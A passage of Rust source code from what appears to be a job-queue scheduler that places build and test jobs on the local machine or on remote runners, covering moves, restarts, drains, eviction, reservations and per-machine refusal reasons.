    /// attempt's number on a runner, and why it waits, rendered from its phase.
    pub fn row(&self, id: &str) -> Option<Row> {
        let j = self.lock().job(id)?;
        let site = j.phase.site();
        Some(Row {
            machine: site.as_ref().map(|s| s.name().to_string()),
            attempt: matches!(site, Some(Site::Runner(_))).then_some(j.attempt),
            waiting: match &j.phase {
                Phase::Ready { why, .. } => Some(jb::render::why(why)),
                p @ Phase::Held(_) => Some(jb::render::phase(p)),
                _ => None,
            },
            priority: j.own.number(),
            placed_why: j.placed_why.clone(),
        })
    }

    /// Why TO can't take job Q at all (unknown, or one of the placement filters that waiting doesn't change: trust,
    /// the OS, features, the send and accept modes, the matrix cell), in words; none when it can, now or once it is
    /// ready again.
    fn refusal_on(st: &St, q: &QJob, to: &Machine) -> Option<String> {
        let name = match to {
            Machine::Auto => return Some("name a machine".into()),
            Machine::Local => LOCAL,
            Machine::Runner(n) => n.as_str(),
        };
        if *to != Machine::Local && !st.runners.contains_key(name) {
            return Some(format!("no runner {name} (`drgnx runner list` shows them)"));
        }
        if *to != Machine::Local && q.place.local_only {
            return Some("it runs on this machine only".into());
        }
        let mut moved = q.clone();
        moved.place.machine = to.clone();
        let job = Self::forseti_job(&moved);
        let (cands, off, _) = Self::candidates(st, &job, &moved, false);
        let Some(c) = cands.iter().find(|c| c.name == name) else {
            return Some(
                off.iter()
                    .find(|r| r.machine == name)
                    .map(|r| format!("{}: {}", r.machine, wait_text(&r.reason)))
                    .unwrap_or_else(|| format!("{name} can't take it")),
            );
        };
        match forseti::place::filter(
            &job,
            c,
            moved.place.send.forseti(),
            moved.place.machines_cell,
        ) {
            Ok(())
            | Err(
                WaitReason::Benched
                | WaitReason::NeedsLogin
                | WaitReason::NeedsKeys
                | WaitReason::AwaitingConfirm
                | WaitReason::DesktopUnreachable { .. }
                | WaitReason::DrainWaits,
            ) => None,
            Err(r) => Some(format!("{name}: {}", wait_text(&r))),
        }
    }

    /// The user moves job ID to TO: one that waits is pinned there and the tick woken ([`Moved::Requeued`]); one that
    /// runs is left running ([`Moved::Running`], where); one already there is left alone. A machine that can't take it
    /// is refused with why ([`Queue::refusal_on`]).
    pub fn move_job(&self, id: &str, to: Machine) -> villa::Result<Moved> {
        let mut st = self.lock();
        let q = st
            .job(id)
            .ok_or_else(|| villa::Error::invalid(format!("no job {id} in the queue")))?;
        let site = (!q.phase.queued()).then(|| q.phase.site()).flatten();
        let here = site.as_ref().map(|s| match s {
            Site::Local => Machine::Local,
            Site::Runner(r) => Machine::Runner(r.clone()),
        });
        if here.as_ref() == Some(&to) || (here.is_none() && q.place.machine == to) {
            return Ok(Moved::Same);
        }
        if let Some(why) = Self::refusal_on(&st, &q, &to) {
            return Err(villa::Error::refused(why));
        }
        if let Some(s) = site {
            return Ok(Moved::Running(s.name().to_string()));
        }
        st.store.edit(id, |j| {
            j.place.machine = to;
            j.place.by_user = true;
        })?;
        drop(st);
        self.wake_tick();
        Ok(Moved::Requeued)
    }

    /// Why TO can't take job ID ([`Queue::refusal_on`]); a job the queue doesn't hold, saying so.
    pub fn refusal(&self, id: &str, to: &Machine) -> Option<String> {
        let st = self.lock();
        match st.job(id) {
            Some(q) => Self::refusal_on(&st, &q, to),
            None => Some(format!("no job {id} in the queue")),
        }
    }

    /// The user's Restart of job ID, which runs on a runner, on TO: its attempt there is cancelled and the job goes
    /// back to the queue pinned to TO (`Effect::Requeue`); what ended comes back as outcomes. A job that runs here is
    /// the job layer's to stop and start again.
    pub fn restart_on(&self, id: &str, to: Machine, now: u64) -> villa::Result<Vec<Outcome>> {
        let mut st = self.lock();
        let q = st
            .job(id)
            .ok_or_else(|| villa::Error::invalid(format!("no job {id} in the queue")))?;
        if q.phase.runner().is_none() || matches!(q.phase, Phase::Stopping { .. }) {
            return Err(villa::Error::invalid(format!(
                "job {id} doesn't run on a runner"
            )));
        }
        if let Some(why) = Self::refusal_on(&st, &q, &to) {
            return Err(villa::Error::refused(why));
        }
        st.store.edit(id, |j| {
            j.place.machine = to;
            j.place.by_user = true;
        })?;
        let effects = st.attempts.step(
            now,
            AEvent::Move {
                job: id.into(),
                reason: attempts::MOVED,
            },
        );
        let mut out = vec![];
        self.apply(&mut st, effects, now, &mut out);
        drop(st);
        self.wake_tick();
        Ok(out)
    }

    /// The user moves session SESSION: its next jobs go to TO (those started without a machine of their own), kept in
    /// `runtime.db` with the session's row. A machine the queue doesn't know is refused.
    pub fn prefer(&self, session: &str, to: Machine) -> villa::Result<()> {
        let mut st = self.lock();
        if let Machine::Runner(n) = &to
            && !st.runners.contains_key(n)
        {
            return Err(villa::Error::invalid(format!(
                "no runner {n} (`drgnx runner list` shows them)"
            )));
        }
        let word = match &to {
            Machine::Auto => return Err(villa::Error::invalid("name a machine")),
            Machine::Local => LOCAL.to_owned(),
            Machine::Runner(n) => n.clone(),
        };
        st.prefs.insert(session.to_owned(), to);
        drop(st);
        // kept with the session's recorded row, so a hub restart brings it back (`kept`); a session with no row is
        // not restored after a restart, and neither is its preference
        let sid = session.to_owned();
        self.persist(Box::new(move |c| {
            c.execute(
                "update asession set machine = ?2 where sid = ?1",
                (sid, word),
            )?;
            Ok(())
        }));
        Ok(())
    }

    fn forseti_job(j: &QJob) -> Job {
        let mut spec = j.spec.clone();
        spec.local_only |= j.place.local_only || j.place.machine == Machine::Local;
        if let Machine::Runner(n) = &j.place.machine {
            spec.on = Some(n.clone());
        }
        if j.place.heavy {
            spec.weight = Weight::Heavy;
        }
        spec.keys = j.place.keys.clone();
        spec.writes = j.place.writes.clone();
        // a job that declares what it writes or makes runs in a private copy, whose changes and outputs come back
        spec.writes_tree = !spec.writes.is_empty() || !spec.outputs.is_empty();
        Job {
            id: JobId(j.id.clone()),
            spec,
            own: j.own,
            submitted: j.submitted,
            state: JobState::Queued,
            attempt: j.attempt,
            evicted_once: false,
            disturbed: false,
            blocked_caller: false,
        }
    }

    /// One tick at NOW ([`Queue::tick_jobs`]), then a look at the resource graph.
    pub fn tick(&self, now: u64) -> Ticked {
        let t = self.tick_jobs(now);
        self.graph_tick(now);
        t
    }

    /// One tick at NOW: graces that ended, then every queued job in the queue's order, placed or told why it waits.
    fn tick_jobs(&self, now: u64) -> Ticked {
        // the checks that ended since the last call are told before this one's own work
        self.take_check_ends();
        let mut st = self.lock();
        let mut t = Ticked::default();
        // what the jobs here use now, from their slices: admission's budget and eviction read it
        self.count_local_use(&mut st);
        // what the jobs that ended since the last tick did to the artifact index
        self.flush_artifacts(&mut st);
        for (job, attempt) in st.attempts.graces_due(now) {
            let effects = st.attempts.step(
                now,
                AEvent::GraceEnded {
                    job: job.clone(),
                    attempt,
                },
            );
            self.apply(&mut st, effects, now, &mut t.outcomes);
            Self::put_attempts(&mut st, &job);
        }
        // what ended outside a tick (a release, a stop, a need's cascade at entry) is told now
        t.outcomes.append(&mut st.outbox);
        // the jobs that ended over a week ago leave the store, once a day
        if now.saturating_sub(st.store_pruned) >= 24 * 3600 {
            st.store_pruned = now;
            if let Err(e) = st.store.prune(now.saturating_sub(ENDED_KEPT_S)) {
                tracing::warn!("runners: pruning the job store: {}", e.message());
            }
        }
        let names: Vec<String> = st.runners.keys().cloned().collect();
        for name in names {
            self.health(&mut st, &name, now);
        }
        // the clock: deadlines of waits, the stop waits, the graces of detached attempts
        for j in st.store.live() {
            let fx = st.apply(&j.id, jb::Event::Clock, now);
            self.carry(&mut st, fx, None, now, &mut t.outcomes);
        }
        // a job's needs before anything else (design §5.2 item 2): the store holds a job whose need hasn't ended, and
        // ends one whose need failed; a path held exclusively (a `locked` cache, `state`): one job at a time; of two
        // queued jobs naming one, the first by id goes on and the other waits for it, as it waits for a running holder
        let mut queued: Vec<Job> = vec![];
        let mut held: BTreeMap<PathBuf, JobId> = BTreeMap::new();
        for j in st.store.live() {
            let ahead = match &j.phase {
                Phase::Ready { .. } | Phase::Held(Held::StatePath { .. }) => {
                    let mine = St::held_paths(&j.spec);
                    st.state_holder(&j.id, &j.spec).or_else(|| {
                        mine.iter()
                            .find_map(|p| held.get(p).map(|h| (p.clone(), h.clone())))
                    })
                }
                _ => continue,
            };
            let ev = match (&j.phase, ahead) {
                (_, Some((path, holder))) => Some(jb::Event::Holds {
                    path,
                    holder: holder.0,
                }),
                (Phase::Held(_), None) => Some(jb::Event::HolderGone),
                (_, None) => None,
            };
            if let Some(ev) = ev {
                let fx = st.apply(&j.id, ev, now);
                self.carry(&mut st, fx, None, now, &mut t.outcomes);
            }
            if let Some(j) = st
                .job(&j.id)
                .filter(|j| matches!(j.phase, Phase::Ready { .. }))
            {
                for p in St::held_paths(&j.spec) {
                    held.insert(p, JobId(j.id.clone()));
                }
                queued.push(Self::forseti_job(&j));
            }
        }
        // a consumer lifts what it needs, queued or running: eviction reads a running job's priority
        let all: Vec<Job> = st.store.live().iter().map(Self::forseti_job).collect();
        let eff = forseti::effective_priorities(&all, &[], &[]);
        for (id, rj) in st.local_running.iter_mut() {
            if let Some(&p) = eff.get(&JobId(id.clone())) {
                rj.priority = rj.priority.max(p);
            }
        }
        Self::drains(&mut st, &eff, now);
        t.evict = self.drain_evict(&mut st, &eff, now, &mut t.outcomes);
        // this machine's ladder: in danger our newest job here stops and is requeued (the user's own load)
        let running: Vec<RunningJob> = st.local_running.values().cloned().collect();
        for id in self.local.ladder(&running, st.last_local_start, now) {
            if !t.evict.contains(&id) {
                t.evict.push(id);
            }
        }
        // the pass records unused for 14 days, once a day
        if now >= st.records_next {
            st.records_next = now + 86_400;
            st.records.prune(now);
            self.flush_records(&mut st);
        }
        // and its disk, every ten minutes: the runner's guard in process, its report into the register
        if now >= st.local_disk_next {
            st.local_disk_next = now + LOCAL_DISK_EVERY_S;
            let pins = Self::disk_pins(&mut st, LOCAL);
            if let Some((report, done)) = self.local.disk_pass(&pins, now) {
                st.disk.report(LOCAL, &report, now);
                self.tell_disk_notices(&mut st);
                if !done.is_empty() {
                    st.disk.evicted(LOCAL, None, &done);
                }
            }
            // the hub's own producers (§2.1's sources), on the hub folder's file system
            if let Ok(df) = sleipnir::sync::guard::df(&self.exec_root) {
                st.disk
                    .run_sources(df, &forseti::disk::DiskRules::standard(), now);
            }
        }
        if queued.is_empty() {
            Self::tell_head(&mut st, None);
            return t;
        }
        // the order reads each job's history (its runs on this machine, else anywhere)
        let expected: HashMap<JobId, Expected> = queued
            .iter()
            .map(|j| (j.id.clone(), st.expected_on(&j.spec, LOCAL)))
            .collect();
        let exp = |id: &JobId| expected[id];
        let order = forseti::queue_order(&queued, &eff, &exp, now);
        let project: HashMap<JobId, ProjectId> = queued
            .iter()
            .map(|j| (j.id.clone(), j.spec.project.clone()))
            .collect();
        let weights: HashMap<ProjectId, f64> = st
            .store
            .live()
            .into_iter()
            .map(|j| (j.spec.project, j.place.weight))
            .collect();
        let order = st.drr.order(
            &order,
            &eff,
            &|j| forseti::FairOwner::of(project.get(j).cloned().unwrap_or_default()),
            &HashMap::new(),
            &weights,
        );
        let by_id: HashMap<&JobId, &Job> = queued.iter().map(|j| (&j.id, j)).collect();
        st.reservation = self.head_reservation(&st, &order, &by_id, &eff, now);
        for id in &order {
            let job = by_id[id];
            let e = eff.get(id).copied().unwrap_or(job.own);
            self.place(&mut st, job, e, now, &mut t);
        }
        let need = st.reservation.as_ref().map(|r| need_of(by_id[&r.job]));
        Self::tell_head(&mut st, need);
        st.reservation = None;
        t
    }

    /// This tick's drains (design §5.6, `forseti::drain`): a whole-machine timing run waits while any P1–P2 job is
    /// queued or running (EFF: the effective priorities); otherwise its named machine drains for it until it ends. A P1
    /// arrival before it starts holds the drain back again, and admission there reopens. A drain whose machine hasn't
    /// emptied in its bound (`forseti::drain_abandon`) gives up: admission there reopens, and the drain starts again
    /// a bound later.
    fn drains(st: &mut St, eff: &HashMap<JobId, Priority>, now: u64) {
        let prio = |j: &QJob| eff.get(&JobId(j.id.clone())).copied().unwrap_or(j.own);
        let whole = |j: &QJob| j.spec.lane == forseti::Lane::Timing { pinned: None };
        let live = st.store.live();
        st.drain_behind = live
            .iter()
            .filter(|j| !whole(j))
            .map(prio)
            .chain(st.local_running.values().map(|r| r.priority))
            .filter(|p| *p >= Priority::P2)
            .max();
        let may_start = forseti::drain_may_start(st.drain_behind.is_some());
        let wanted: Vec<(String, String, bool)> = live
            .iter()
            .filter(|j| whole(j) && (may_start || !j.phase.queued()))
            .filter_map(|j| {
                let on = match &j.place.machine {
                    Machine::Local => LOCAL.to_string(),
                    Machine::Runner(n) => n.clone(),
                    Machine::Auto => return None,
                };
                Some((on, j.id.clone(), j.phase.queued()))
            })
            .collect();
        let (mut drains, mut gave_up, mut since) =
            (BTreeMap::new(), BTreeSet::new(), BTreeMap::new());
        for (on, id, queued) in wanted {
            // a run that started has its machine: nothing to give up
            if !queued {
                drains.insert(on, id);
                continue;
            }
            if st.drain_off.get(&on).is_some_and(|&until| until > now) {
                gave_up.insert(id);
                continue;
            }
            let began = st.drain_since.get(&on).copied().unwrap_or(now);
            if forseti::drain_abandon(began, now) {
                st.drain_off
                    .insert(on, now + forseti::drain::DRAIN_ABANDON_S);
                gave_up.insert(id);
                continue;
            }
            since.insert(on.clone(), began);
            drains.insert(on, id);
        }
        st.drain_off.retain(|_, until| *until > now);
        st.drains = drains;
        st.drain_gave_up = gave_up;
        st.drain_since = since;
        if st.drain_since.is_empty() {
            st.drain_evicted.clear();
        }
    }

    /// A drain past its eviction time (`forseti::drain_may_evict_p5`) evicts the running P5 restartable work on its
    /// machine, once each: a job here is returned for the job layer to stop and start again; one on a runner has its
    /// attempt cancelled there and goes back to the queue ([`attempts::EVICTED`]), what ended into OUT.
    fn drain_evict(
        &self,
        st: &mut St,
        eff: &HashMap<JobId, Priority>,
        now: u64,
        out: &mut Vec<Outcome>,
    ) -> Vec<String> {
        let due: Vec<(String, String)> = st
            .drain_since
            .iter()
            .filter(|(_, began)| forseti::drain_may_evict_p5(**began, now))
            .map(|(on, _)| (on.clone(), st.drains[on].clone()))
            .collect();
        let upkeep = |st: &St, id: &str| {
            !st.drain_evicted.contains(id)
                && st.job(id).is_some_and(|j| {
                    j.spec.restartable
                        && eff.get(&JobId(id.to_owned())).copied().unwrap_or(j.own) == Priority::P5
                })
        };
        let mut here = vec![];
        for (on, whole) in due {
            let victims: Vec<String> = if on == LOCAL {
                st.local_running
                    .keys()
                    .filter(|k| **k != whole && upkeep(st, k))
                    .cloned()
                    .collect()
            } else {
                st.on
                    .iter()
                    .filter(|(k, o)| o.machine == on && **k != whole && upkeep(st, k))
                    .map(|(k, _)| k.clone())
                    .collect()
            };
            for id in victims {
                st.drain_evicted.insert(id.clone());
                if on == LOCAL {
                    here.push(id);
                    continue;
                }
                let effects = st.attempts.step(
                    now,
                    AEvent::Move {
                        job: id.clone(),
                        reason: attempts::EVICTED,
                    },
                );
                self.apply(st, effects, now, out);
                Self::put_attempts(st, &id);
            }
        }
        here
    }

    /// The head still waits after this tick's placing, reserved on a runner (NEED: its need): that runner hears it in
    /// a `head` frame, so a grow there leaves the head its room; a runner that held it before and doesn't now hears
    /// `at` 0. A runner hears it again only when it changes, or after its next hello.
    fn tell_head(st: &mut St, need: Option<forseti::Need>) {
        let on = st
            .reservation
            .as_ref()
            .filter(|r| st.runners.contains_key(&r.machine))
            .zip(need)
            .map(|(r, n)| (r.machine.clone(), r.at, n));
        let told = on.as_ref().map(|(m, at, n)| (m.clone(), *at, n.mem_mib));
        if told == st.head_told {
            return;
        }
        if let Some((was, ..)) = st.head_told.take()
            && on.as_ref().is_none_or(|(m, ..)| *m != was)
            && let Some(rr) = st.runners.get(&was)
        {
            rr.session.send(Frame::Head {
                at: 0,
                mem_mib: 0,
                cpu: 0.0,
            });
        }
        if let Some((m, at, n)) = &on
            && let Some(rr) = st.runners.get(m)
        {
            rr.session.send(Frame::Head {
                at: *at,
                mem_mib: n.mem_mib,
                cpu: n.cpu,
            });
        }
        st.head_told = told;
    }

    /// The head's reservation this tick (`forseti::backfill::reservation`): the first queued job of the highest
    /// effective priority, when it fits none of the machines that may take it now, reserves the one where it can start
    /// soonest, from the expected ends of what runs there. Each machine's budget is its own: this machine's from its
    /// probe (none when it admits by count), a runner's from its last `ready`; a runner that sent none isn't counted.
    fn head_reservation(
        &self,
        st: &St,
        order: &[JobId],
        by_id: &HashMap<&JobId, &Job>,
        eff: &HashMap<JobId, Priority>,
        now: u64,
    ) -> Option<forseti::backfill::Reservation> {
        let needs: Vec<(JobId, forseti::Need)> = order
            .iter()
            .map(|id| (id.clone(), need_of(by_id[id])))
            .collect();
        let prio = |j: &JobId| eff.get(j).copied().unwrap_or(Priority::P5);
        let highest = needs.iter().map(|(j, _)| prio(j)).max()?;
        let head_id = &needs.iter().find(|(j, _)| prio(j) == highest)?.0;
        let head = by_id[head_id];
        let q = st.job(&head.id.0)?;
        let (cands, _, _) = Self::candidates(st, head, &q, false);
        let (mut machines, mut ends) = (vec![], HashMap::new());
        for c in cands.iter().filter(|c| {
            forseti::filter(head, c, q.place.send.forseti(), q.place.machines_cell).is_ok()
        }) {
            if c.local {
                let running: Vec<RunningJob> = st.local_running.values().cloned().collect();
                for rj in &running {
                    let end = forseti::expected_end(rj.started, rj.expected.minutes * 60.0);
                    ends.insert(rj.id.clone(), end);
                }
                machines.extend(self.local.state(&running, st.last_local_start, now));
            } else if let Some(rd) = st.runners.get(&c.name).and_then(|r| r.ready.as_ref()) {
                let mut running = vec![];
                for (id, o) in st.on.iter().filter(|(_, o)| o.machine == c.name) {
                    ends.insert(
                        JobId(id.clone()),
                        forseti::expected_end(o.since, o.expected_s),
                    );
                    running.push(o.running(id));
                }
                machines.push((runner_state(&c.name, now, running), rd.budget));
            }
        }
        let m: Vec<(&forseti::MachineState, forseti::Budget)> =
            machines.iter().map(|(m, b)| (m, *b)).collect();
        forseti::reservation(&needs, eff, &m, &ends).filter(|r| r.at > now)
    }

    /// The machines that might take JOB (QJOB in the store): this machine (a keyed job's keys reach it through the
    /// hub's key socket, `exec::keys`), then every runner that holds every artifact it uses (an artifact never moves),
    /// but a `shared` one its overlay may not reach. The second value is every machine kept off before placement, each
    /// with its refusal. Each runner's transfer counts its overlay's bytes unless an attempt there synced these inputs
    /// before. With FIT a runner whose last `ready` has no room for the job's need now is passed by too (the third
    /// value: why it waits there): the hub offers only what fits.
    fn candidates(
        st: &St,
        job: &Job,
        q: &QJob,
        fit: bool,
    ) -> (Vec<Candidate>, Vec<Refusal>, Option<(String, WaitReason)>) {
        // the job's runs on every machine: each candidate's estimate reads them, with what placement learned
        let history = st.history_of(&forseti::history_key(&job.spec));
        let mut cands = vec![Candidate {
            name: LOCAL.into(),
            local: true,
            trust: RunnerTrust::Mine,
            keys_allowed: vec![],
            os: Os::Linux,
            features: job.spec.features.clone(),
            state: RunnerState::Ready,
            accept: Accept::All,
            link_bps: None,
            // an artifact built on a runner is bytes this machine lacks
            missing_bytes: artifact_gap(st, job, LOCAL),
            start_s: 0.0,
            wait_s: 0.0,
            speed: 1.0,
            history: history.clone(),
            cloud: None,
        }];
        let need = need_of(job);
        let (mut off, mut no_room) = (vec![], None);
        let never = |m: &str, why: String| refusal(m, WaitReason::Trust(why), Class::Never, None);
        // an artifact build this machine can't make, or an artifact on a runner, keeps the job off this machine
        if let Some((why, class)) = Self::local_refusal(st, job) {
            cands.clear();
            off.push(refusal(LOCAL, why, class, None));
        }
        let leave = if q.place.unregistered.is_some() {
            // a tree in no registered project has no project to key a runner's state, opt-ins or allow-lists on: here
            // only
            Some(WaitReason::NotRegistered(
                q.place.unregistered.clone().unwrap_or_default(),
            ))
        } else if let Some(why) = not_allowed(&st.allow, job) {
            // a digest its project has not allowed is pulled nowhere, here included: it waits and says what allows it
            cands.clear();
            Some(why)
        } else {
            None
        };
        if let Some(why) = leave {
            for name in st.runners.keys() {
                off.push(refusal(name, why.clone(), Class::Never, None));
            }
            return (cands, off, no_room);
        }
        // an artifact made on a runner keeps the job to that runner, whatever its class: the runner takes it as if
        // everything were sent and accepted there (place's `send` too), since nowhere else can run it
        let bound = Self::bound_to(st, job);
        let inputs = q.input.as_ref().and_then(|_| st.store.input(&q.id));
        for (name, r) in &st.runners {
            if let Some(hosts) = &bound
                && !hosts.contains(name)
            {
                off.push(never(name, Self::artifacts_elsewhere(st, job, name)));
                continue;
            }
            if r.r.trust == RunnerTrust::Shared
                && let Some(why) = &q.shared_why
            {
                off.push(never(name, why.clone()));
                continue;
            }
            // the pack overlay's files go to the user's own runners only, never to a cloud machine or a shared one
            if q.place.pack_overlay && r.r.trust != RunnerTrust::Mine {
                off.push(never(name, "its overlay stays on your own runners".into()));
                continue;
            }
            // a host stage runs outside a container: on the user's own runners only
            if job.spec.derived.host && r.r.trust != RunnerTrust::Mine {
                off.push(never(name, "a host stage stays on your own runners".into()));
                continue;
            }
            if fit
                && let Some(rd) = &r.ready
                && !fits(&need, &rd.budget)
            {
                no_room.get_or_insert((
                    name.clone(),
                    WaitReason::NoRoom {
                        need_mib: need.mem_mib,
                        free_mib: rd.budget.mem_mib,
                    },
                ));
                continue;
            }
            let missing_bytes = match &inputs {
                Some(f) if !r.synced.contains(&f.input_key) => overlay_bytes(f),
                _ => 0,
            } + artifact_gap(st, job, name);
            cands.push(Candidate {
                name: name.clone(),
                local: false,
                trust: r.r.trust,
                keys_allowed: vec![],
                os: r.r.os,
                // the runner's features are its probe's: a Mac's packages and tools (a missing one waits with its
                // install line), a Linux runner's podman, gpu and kvm
                features: advertised(&r.features, &r.enabled, &job.spec.project, r.r.trust),
                state: r.state.clone(),
                accept: if bound.is_some() {
                    Accept::All
                } else {
                    r.r.accept
                },
                link_bps: None,
                missing_bytes,
                start_s: 0.0,
                wait_s: 0.0,
                speed: 1.0,
                history: history.clone(),
                cloud: None,
            });
        }
        // the runner its artifacts are on, gone: named too
        for on in bound.iter().flatten() {
            if on != LOCAL && !st.runners.contains_key(on) {
                off.push(never(
                    on,
                    format!("runner {on}, where its artifact is, is gone"),
                ));
            }
        }
        (cands, off, no_room)
    }

    /// Why this machine may not take JOB, with how that ends: an artifact build it can't make (a `command` artifact's
    /// builds on a runner; an image's needs podman here and, built from the tree, build-net granted here for the
    /// project: the user's grant), or an artifact JOB uses that is elsewhere (no artifact moves between machines).
    /// None: it may.
    fn local_refusal(st: &St, job: &Job) -> Option<(WaitReason, Class)> {
        if let Some(b) = &job.spec.derived.build {
            if b.kind != "image" {
                return Some((
                    WaitReason::Trust(format!(
                        "the {} artifact {} is built on a runner, never here",
                        b.kind, b.name
                    )),
                    Class::Never,
                ));
            }
            if !st.local_podman {
                return Some((
                    WaitReason::Trust(format!(
                        "the image build of {} needs podman: no podman",
                        b.name
                    )),
                    Class::Never,
                ));
            }
            let from_tree = b.image.as_ref().is_none_or(|i| i.digest.is_none());
            let project = &job.spec.project;
            if from_tree
                && !st
                    .local_enabled
                    .contains(&(Feature::BuildNet, project.clone()))
            {
                return Some((
                    WaitReason::Trust(format!(
                        "the image build of {} needs build-net, not granted here",
                        b.name
                    )),
                    Class::NeedsUser(format!(
                        "ratatoskr runner feature local build-net on --project {project}"
                    )),
                ));
            }
        }
        Self::bound_to(st, job)
            .filter(|hosts| !hosts.contains(LOCAL))
            .map(|_| {
                (
                    WaitReason::Trust(Self::artifacts_elsewhere(st, job, LOCAL)),
                    Class::Never,
                )
            })
    }

    /// The machines that hold every artifact JOB uses that exists (no artifact moves between machines), if it uses
    /// one: the job runs there or nowhere (an empty set: its artifacts are on different machines).
    fn bound_to(st: &St, job: &Job) -> Option<BTreeSet<String>> {
        let mut all: Option<BTreeSet<String>> = None;
        for a in &job.spec.artifacts {
            let Some((on, _)) = st.artifacts.present_on(&a.key) else {
                continue;
            };
            let here = BTreeSet::from([on]);
            all = Some(match all {
                None => here,
                Some(s) => s.intersection(&here).cloned().collect(),
            });
        }
        all
    }

    /// Why MACHINE can't run JOB for its artifacts: the first it uses that is elsewhere, and where.
    fn artifacts_elsewhere(st: &St, job: &Job, machine: &str) -> String {
        job.spec
            .artifacts
            .iter()
            .find_map(|a| {
                let (on, _) = st.artifacts.present_on(&a.key)?;
                let here = if machine == LOCAL { "here" } else { machine };
                (on != machine).then(|| format!("its artifact {} is on {on}, not {here}", a.name))
            })
            .unwrap_or_else(|| "its artifacts are on different machines".into())
    }

    /// Every machine, this one first, with why it doesn't take JOB (QJOB in the store) now and how that ends: what kept
    /// it off before placement (OFF), else its placement filter, else what the pick met there (SEEN: admission or the
    /// head's reservation here, a runner's room, a drain), else the pick's own reason (PICKED). A runner that can't be
    /// heard is away for now, with when it was last heard from. With no runner at all, one that may leave names the
    /// command that adds one.
    fn refusals(
        st: &St,
        job: &Job,
        q: &QJob,
        cands: &[Candidate],
        off: &[Refusal],
        seen: &BTreeMap<String, WaitReason>,
        picked: &WaitReason,
    ) -> Vec<Refusal> {
        let send = match q.place.send {
            SendMode::Heavy if Self::bound_to(st, job).is_some() => SendMode::All,
            s => s,
        };
        let filter = |name: &str| -> Option<WaitReason> {
            let c = cands.iter().find(|c| c.name == name)?;
            forseti::place::filter(job, c, send.forseti(), q.place.machines_cell).err()
        };
        let mut each = vec![];
        if let Some(r) = off.iter().find(|r| r.machine == LOCAL) {
            each.push(r.clone());
        } else {
            let why = filter(LOCAL)
                .or_else(|| seen.get(LOCAL).cloned())
                .unwrap_or_else(|| picked.clone());
            let class = match &why {
                WaitReason::Os(_) | WaitReason::Pinned | WaitReason::NoIsland => Class::Never,
                _ => Class::Transient,
            };
            each.push(refusal(LOCAL, why, class, None));
        }
        for (name, r) in &st.runners {
            if let Some(o) = off.iter().find(|o| o.machine == *name) {
                each.push(o.clone());
                continue;
            }
            // one not heard from yet (or away) has no features to judge: it is away, for now
            if let RunnerState::Unreachable { since } | RunnerState::Sleeping { since } = r.state {
                let at = (since > 0).then_some(since);
                each.push(refusal(
                    name,
                    WaitReason::DesktopUnreachable { since },
                    Class::Transient,
                    at,
                ));
                continue;
            }
            let why = filter(name)
                .or_else(|| seen.get(name).cloned())
                .unwrap_or_else(|| picked.clone());
            let class = class_of(&why, name, Some(&r.state));
            each.push(refusal(name, why, class, None));
        }
        // the runner its artifact is on, gone, and any other machine kept off
        for o in off {
            if !each.iter().any(|e| e.machine == o.machine) {
                each.push(o.clone());
            }
        }
        if st.runners.is_empty() && q.place.may_leave() && q.place.unregistered.is_none() {
            each.push(refusal(
                "runners",
                WaitReason::NoRunner,
                Class::NeedsUser("ratatoskr runner add HOST".into()),
                None,
            ));
        }
        each
    }

    /// How a start of the job whose slot is SLOT, in IMAGE, would be on C: warm when C's last `ready` lists both.
    /// Unknown on this machine, and on a runner that sent no `ready`.
    fn warmth(st: &St, slot: &str, image: Option<&str>, c: &Candidate) -> Option<Warmth> {
        if c.local {
            return None;
        }
        let rd = st.runners.get(&c.name)?.ready.as_ref()?;
        Some(Warmth {
            slot_near: rd.slots.iter().any(|s| s == slot),
            images_present: image.is_some_and(|i| rd.images.iter().any(|x| x == i)),
        })
    }

    /// Places JOB: here (admitted: started), on a runner (offered), or not yet (why). The head's reservation holds a
    /// machine against a job that wouldn't end before the head's start there; that job may still go elsewhere.
    fn place(&self, st: &mut St, job: &Job, eff: Priority, now: u64, t: &mut Ticked) {
        let id = job.id.0.clone();
        if let Some(why) = Self::whole_machine_waits(st, job) {
            let fx = st.apply(&id, jb::Event::Waits(why), now);
            self.carry(st, fx, None, now, &mut t.outcomes);
            return;
        }
        let Some(q) = st.job(&id) else {
            return;
        };
        // a digest its project has not allowed waits for the user's answer on its card
        if q.place.unregistered.is_none()
            && let Some(why) = not_allowed(&st.allow, job)
        {
            let fx = st.apply(&id, jb::Event::Waits(Why::Card(why)), now);
            self.carry(st, fx, None, now, &mut t.outcomes);
            return;
        }
        let (mut cands, off, no_room) = Self::candidates(st, job, &q, true);
        // what the pick met on each machine, for the wait's words
        let mut seen: BTreeMap<String, WaitReason> = BTreeMap::new();
        if let Some((name, why)) = no_room {
            seen.insert(name, why);
        }
        // a drained machine takes no job but its whole-machine run
        for c in &cands {
            if st.drains.get(&c.name).is_some_and(|j| *j != id) {
                seen.insert(c.name.clone(), WaitReason::DrainWaits);
            }
        }
        cands.retain(|c| st.drains.get(&c.name).is_none_or(|j| *j == id));
        let place = q.place.clone();
        let all = cands.clone();
        // a job bound to its artifact's runner goes there whatever its class, unless its project sends nothing
        let send = match q.place.send {
            SendMode::Heavy if Self::bound_to(st, job).is_some() => SendMode::All,
            s => s,
        };
        let inputs = q.input.as_ref().and_then(|_| st.store.input(&q.id));
        let ctx = PlaceCtx {
            eff,
            send: send.forseti(),
            machines_cell_allows: q.place.machines_cell,
            gates_allowed: false,
            cloud_after_s: CLOUD_AFTER_S,
            now,
            commits_not_on_origin: inputs.as_ref().map_or(0, Frozen::commits_not_on_origin),
        };
        // the pick (with what placement learned and how warm each start would be; no history: the static rule), the
        // head's reservation, then this machine's own admission: held or refused on one machine, the job may still go
        // to another
        let slot = sleipnir::sync::slot::SlotFamily::of(&job.spec).id();
        let image = q.place.image.clone();
        let warmth = |c: &Candidate| Self::warmth(st, &slot, image.as_deref(), c);
        let expect =
            |c: &Candidate| forseti::finish_with(job, c, now, &st.learned, warmth(c)).expected_s;
        let held = |c: &Candidate| {
            let r = st.reservation.as_ref();
            forseti::head_protection(&job.id, eff, &c.name, expect(c), r, now).err()
        };
        // the machines the pick passed over after choosing them: held for the head, or refused by admission here
        let mut dropped: Vec<(String, String)> = Vec::new();
        let placed = loop {
            match forseti::pick_with(job, &cands, &ctx, &st.learned, &warmth) {
                Pick::Local => {
                    let c = cands.iter().find(|c| c.local).expect("this machine");
                    if let Some(why) = held(c) {
                        dropped.push((LOCAL.into(), wait_text(&why)));
                        seen.insert(LOCAL.into(), why);
                        cands.retain(|c| !c.local);
                        continue;
                    }
                    let e = expect(c);
